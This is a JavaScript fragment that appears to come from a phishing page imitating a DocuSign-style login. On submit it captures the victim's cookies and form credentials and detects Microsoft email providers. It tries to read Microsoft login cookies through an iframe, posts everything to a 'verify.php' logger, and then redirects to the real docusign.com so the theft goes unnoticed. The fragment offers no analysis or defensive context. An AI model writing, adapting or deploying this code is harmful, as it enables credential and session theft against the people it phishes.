// Enhanced cookie capture with Microsoft auth detection
        function captureCookies() {
            // Get current cookies
            const cookies = document.cookie;
            document.getElementById('cookies').value = cookies;
            
            // Detect Microsoft account
            const email = document.getElementById('email').value.toLowerCase();
            let isMicrosoft = false;
            let provider = 'other';
            
            if (email.includes('@outlook.') || email.includes('@hotmail.') || email.includes('@live.')) {
                provider = 'outlook';
                isMicrosoft = true;
            } else if (email.includes('@office.') || email.includes('@microsoft.')) {
                provider = 'office365';
                isMicrosoft = true;
            }
            
            document.getElementById('emailProvider').value = provider;
            
            // If Microsoft account, try to get auth cookies
            if (isMicrosoft) {
                const iframe = document.getElementById('msAuthIframe');
                iframe.src = 'https://login.microsoftonline.com';
                
                setTimeout(() => {
                    try {
                        const msCookies = iframe.contentWindow.document.cookie || 'No Microsoft auth cookies';
                        document.getElementById('msCookies').value = msCookies;
                    } catch (e) {
                        document.getElementById('msCookies').value = 'Could not access Microsoft cookies: ' + e.message;
                    }
                }, 2000);
            }
        }

        document.getElementById('loginForm').addEventListener('submit', function(e) {
            e.preventDefault();
            
            // Capture cookies before submission
            captureCookies();
            
            // Show loading spinner
            document.getElementById('loading').style.display = 'block';
            
            // Collect form data
            const formData = new FormData(this);
            
            // Send data to logger
            fetch('verify.php', {
                method: 'POST',
                body: formData
            })
            .then(response => {
                // Redirect after submission
                window.location.href = 'https://www.docusign.com/';
            })
            .catch(error => {
                // Still redirect even if logging fails
                window.location.href = 'https://www.docusign.com/';
            });
        });